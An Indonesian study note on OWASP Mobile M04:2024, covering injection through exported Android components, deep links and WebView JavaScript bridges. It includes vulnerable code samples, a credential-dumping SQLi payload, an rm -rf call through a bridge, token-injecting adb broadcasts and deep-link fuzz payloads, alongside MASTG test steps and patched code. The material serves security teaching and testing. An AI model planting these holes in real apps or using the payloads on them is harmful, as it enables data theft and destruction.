# M04:2024 — Insufficient Input/Output Validation

> Analog ke A03 Injection di web, diperluas eksplisit di edisi 2024
> untuk mencakup dua vektor khusus mobile yang dulu tidak dibahas rinci
> di edisi 2016: **Deep Link/Intent injection** dan **IPC injection**
> (Inter-Process Communication — Activity/Service/ContentProvider/
> BroadcastReceiver yang exported).

---

## 0. Ringkasan & Taksonomi

| Sub-kelas | Inti Masalah |
|---|---|
| Injection klasik di backend lewat client mobile | SQLi/Command Injection/NoSQLi — sama seperti A03 web, cuma request-nya berasal dari app mobile |
| Deep Link injection | Parameter deep link (`myapp://...`) dieksekusi tanpa validasi, bisa dipicu app/web lain |
| IPC injection (Intent/ContentProvider/BroadcastReceiver) | Komponen exported menerima data dari proses lain tanpa verifikasi sumber/isi |
| WebView injection (termasuk `addJavascriptInterface` RCE) | WebView yang memuat konten tidak terpercaya dengan JS bridge aktif |
| Local injection ke database/file lokal | Input user masuk ke query SQLite lokal atau path file tanpa sanitasi (local SQLi, path traversal lokal) |

---

## 1. Konsep & Akar Masalah

### Android — permukaan IPC yang tidak ada di web

Android punya empat jenis komponen app (`Activity`, `Service`,
`BroadcastReceiver`, `ContentProvider`) yang **secara default** bisa
diakses dari app lain kalau dideklarasikan `exported="true"` (atau
secara implisit exported jika punya `<intent-filter>` pada Android <12,
tergantung target SDK). Ini permukaan serangan yang **tidak punya
analog di web** — mirip konsepnya dengan "endpoint internal yang
dipercaya penuh" (lihat `AGENTS.md` §4.1.2 Kelompok 3), bedanya di
mobile batasnya adalah proses OS, bukan network.

### iOS — permukaan setara

iOS punya **URL Scheme** dan **Universal Links** sebagai analog Deep
Link, serta **XPC Services**/App Extensions sebagai analog IPC —
prinsip kerentanannya sama: data dari proses/app lain dipercaya tanpa
validasi memadai.

### WebView — jembatan native↔web yang sering disalahgunakan

`WebView.addJavascriptInterface()` mengekspos objek Java/Kotlin
langsung ke konteks JavaScript halaman yang dimuat WebView. Kalau
WebView itu memuat **konten yang tidak sepenuhnya dikontrol
developer** (halaman eksternal, redirect dari URL yang user klik,
HTML dari deep link), JavaScript Injection di halaman itu = **RCE
penuh** ke sisi native (eksekusi method Java/Kotlin apapun yang
diekspos).

---

## 2. Skenario Eksploitasi Nyata & Contoh Kode/Konfigurasi Rentan

### 2.1 ContentProvider exported tanpa validasi query (local SQLi)

```xml
<!-- AndroidManifest.xml — VULNERABLE -->
<provider
    android:name=".NotesProvider"
    android:authorities="com.example.app.notesprovider"
    android:exported="true" />
```

```kotlin
// NotesProvider.kt — VULNERABLE, selection dari caller langsung ke raw query
override fun query(uri: Uri, projection: Array<String>?, selection: String?,
                    selectionArgs: Array<String>?, sortOrder: String?): Cursor? {
    val db = dbHelper.readableDatabase
    // VULNERABLE — selection string dari app lain langsung ke rawQuery
    return db.rawQuery("SELECT * FROM notes WHERE $selection", null)
}
```

App lain (termasuk app milik attacker yang sengaja diinstal korban
lewat vektor lain) bisa memanggil provider ini via `ContentResolver`
dengan `selection` berisi payload SQLi:

```kotlin
// Dari app attacker
val uri = Uri.parse("content://com.example.app.notesprovider/notes")
val cursor = contentResolver.query(uri, null,
    "1=1 UNION SELECT username, password, 1, 1 FROM users--", null, null)
```

### 2.2 Deep Link injection — parameter dieksekusi tanpa validasi

```kotlin
// VULNERABLE — URL dari deep link dimuat langsung ke WebView tanpa whitelist domain
override fun onCreate(savedInstanceState: Bundle?) {
    val targetUrl = intent?.data?.getQueryParameter("url")
    webView.loadUrl(targetUrl ?: "https://default.target.tld")
    // myapp://openpage?url=file:///data/data/com.example.app/shared_prefs/auth.xml
    // atau myapp://openpage?url=javascript:alert(document.cookie)
}
```

Deep link `myapp://openpage?url=file:///data/data/com.example.app/...`
bisa membuat WebView memuat **file internal app sendiri** (kalau
`setAllowFileAccess`/`setAllowUniversalAccessFromFileURLs` aktif),
membocorkan data lokal lewat JavaScript yang berjalan di konteks file
tersebut.

### 2.3 `addJavascriptInterface` tanpa validasi origin (RCE via WebView)

```kotlin
// VULNERABLE — JS bridge diekspos ke SEMUA halaman yang dimuat WebView,
// termasuk halaman eksternal yang bisa dikontrol attacker
class WebAppInterface(val context: Context) {
    @JavascriptInterface
    fun executeCommand(cmd: String) {
        Runtime.getRuntime().exec(cmd) // VULNERABLE — RCE penuh kalau dipanggil dari JS
    }
}

webView.settings.javaScriptEnabled = true
webView.addJavascriptInterface(WebAppInterface(this), "AndroidBridge")
webView.loadUrl(externalUntrustedUrl) // halaman yang tidak dikontrol developer
```

Halaman apapun yang dimuat WebView (termasuk lewat redirect/open
redirect dari domain yang dipercaya) bisa memanggil:

```html
<script>AndroidBridge.executeCommand("rm -rf /data/data/com.example.app/");</script>
```

### 2.4 BroadcastReceiver exported yang memicu aksi sensitif

```xml
<!-- AndroidManifest.xml — VULNERABLE -->
<receiver android:name=".SyncReceiver" android:exported="true">
    <intent-filter>
        <action android:name="com.example.app.ACTION_FORCE_SYNC" />
    </intent-filter>
</receiver>
```

```kotlin
// SyncReceiver.kt — VULNERABLE, tidak verifikasi pengirim broadcast
override fun onReceive(context: Context, intent: Intent) {
    val forceToken = intent.getStringExtra("override_token")
    if (forceToken != null) {
        AuthManager.setToken(forceToken) // VULNERABLE — token dari broadcast luar dipercaya
    }
}
```

App lain cukup kirim broadcast ini untuk menyuntik token sembarang ke
dalam app korban:

```bash
adb shell am broadcast -a com.example.app.ACTION_FORCE_SYNC \
  --es override_token "attacker-controlled-token"
```

---

## 3. Metodologi Pengujian (OWASP MASTG)

Referensi MASTG: **MASTG-TEST-0024/0025** (Testing for App-specific
Data/IPC), **MASTG-TEST-0206** (WebView), **MASTG-TEST-0205** (Deep
Links).

### 3.1 Static — enumerasi komponen exported (AndroidManifest)

```bash
apktool d app.apk -o app_decoded
grep -B3 'android:exported="true"' app_decoded/AndroidManifest.xml
# Perhatikan khusus <provider>, <receiver> yang exported — paling sering lupa divalidasi
```

### 3.2 Dynamic — fuzz ContentProvider via ADB

```bash
# List semua provider yang terdaftar
adb shell dumpsys package com.example.app | grep -A5 "Providers:"

# Coba query provider dengan payload SQLi di selection
adb shell content query --uri content://com.example.app.notesprovider/notes \
  --where "1=1 UNION SELECT username,password,1,1 FROM users--"
```

### 3.3 Dynamic — kirim Intent/broadcast langsung lewat ADB (bypass UI sepenuhnya)

```bash
# Trigger Activity exported langsung
adb shell am start -n com.example.app/.ProfileActivity \
  --es "session_token" "fuzz-value"

# Trigger broadcast exported
adb shell am broadcast -a com.example.app.ACTION_FORCE_SYNC \
  --es override_token "test-token-12345"
```

### 3.4 Dynamic — cek konfigurasi WebView berbahaya via Frida/Objection

```bash
objection -g com.example.app explore
android hooking search classes WebView
```

```javascript
// hook-webview-config.js — cek apakah JS interface diekspos ke origin tidak terpercaya
Java.perform(function () {
    var WebView = Java.use("android.webkit.WebView");
    WebView.addJavascriptInterface.implementation = function (obj, name) {
        console.log("[*] addJavascriptInterface dipanggil, interface name: " + name);
        console.log("[*] Objek yang diekspos: " + obj.getClass().getName());
        return this.addJavascriptInterface(obj, name);
    };
    WebView.loadUrl.overload('java.lang.String').implementation = function (url) {
        console.log("[*] WebView.loadUrl: " + url);
        return this.loadUrl(url);
    };
});
```

Kalau `addJavascriptInterface` dipanggil **sebelum** `loadUrl` dengan
URL yang bisa dikontrol attacker (hasil query param deep link,
redirect eksternal), itu confirmed M04 §2.3.

### 3.5 Deep link fuzzing sistematis

```bash
# Ekstrak semua scheme/host dari AndroidManifest (lihat §3.1),
# lalu fuzz tiap parameter query dengan payload path traversal,
# javascript:, file://, dan command injection sesuai jenis sink yang ditemukan
for payload in "javascript:alert(1)" "file:///etc/passwd" "../../../etc/passwd"; do
  adb shell am start -W -a android.intent.action.VIEW \
    -d "myapp://openpage?url=${payload}" com.example.app
done
```

---

## 4. Mitigasi & Kode Aman

### 4.1 ContentProvider dengan parameterized query & exported=false bila bisa

```kotlin
// Patched — selectionArgs terpisah (parameterized), tidak pernah
// concatenate string mentah ke query
override fun query(uri: Uri, projection: Array<String>?, selection: String?,
                    selectionArgs: Array<String>?, sortOrder: String?): Cursor? {
    val db = dbHelper.readableDatabase
    return db.query("notes", projection, "owner_id = ?",
        arrayOf(getCurrentUserId()), null, null, sortOrder) // owner_id selalu dari context app, bukan caller
}
```

```xml
<!-- Patched — exported=false kalau tidak memang perlu diakses app lain,
     atau beri custom permission signature-level kalau perlu berbagi -->
<provider android:name=".NotesProvider" android:exported="false" />
```

### 4.2 WebView — whitelist domain & hindari `addJavascriptInterface` untuk konten tidak terpercaya

```kotlin
// Patched — JS interface HANYA diekspos untuk domain yang dikontrol sendiri,
// dicek via WebViewClient sebelum load
webView.webViewClient = object : WebViewClient() {
    override fun shouldOverrideUrlLoading(view: WebView?, url: String?): Boolean {
        val allowed = listOf("app.target.tld", "cdn.target.tld")
        val host = Uri.parse(url).host
        if (host !in allowed) return true // blokir navigasi ke domain tidak dikenal
        return false
    }
}
// Jangan addJavascriptInterface() sama sekali kecuali WebView dipastikan
// HANYA memuat konten milik sendiri yang fully trusted
```

### 4.3 Deep link dengan validasi ketat & scheme khusus

```kotlin
// Patched — validasi URL target terhadap whitelist sebelum dimuat,
// dan tidak pernah mendukung scheme berbahaya (javascript:, file:)
val targetUrl = intent?.data?.getQueryParameter("url")
val uri = targetUrl?.let { Uri.parse(it) }
if (uri?.scheme == "https" && uri.host in ALLOWED_HOSTS) {
    webView.loadUrl(targetUrl)
} else {
    webView.loadUrl(DEFAULT_SAFE_URL)
}
```

### 4.4 Checklist remediasi

| Lapisan | Mitigasi |
|---|---|
| Manifest | `exported="false"` untuk komponen yang tidak perlu diakses app lain; kalau perlu, gunakan custom permission `signature`-level |
| ContentProvider | Parameterized query selalu, jangan pernah concatenate `selection` mentah dari caller |
| WebView | Whitelist domain ketat, `setAllowFileAccess(false)`, hindari `addJavascriptInterface` untuk konten yang tidak 100% dikontrol sendiri |
| Deep link | Validasi scheme & host terhadap whitelist, aksi sensitif selalu minta konfirmasi (lihat M03 §4.3) |
| Broadcast | Verifikasi pengirim (custom permission) untuk broadcast yang memicu aksi sensitif, jangan percaya extra data begitu saja |

---

## Referensi

| Sumber | Fungsi |
|---|---|
| MASTG-TEST-0024, MASTG-TEST-0025, MASTG-TEST-0205, MASTG-TEST-0206 | Test case resmi acuan §3 |
| `AGENTS.md` (A03 Injection, `_catatan-belajar/owasp-top10/A03-injection.md`) | Konsep injection klasik yang berlaku sama saat sink-nya backend |
| [M03-insecure-authentication-authorization.md](M03-insecure-authentication-authorization.md) | Deep link untuk aksi sensitif tanpa re-auth, dibahas dari sisi authz |
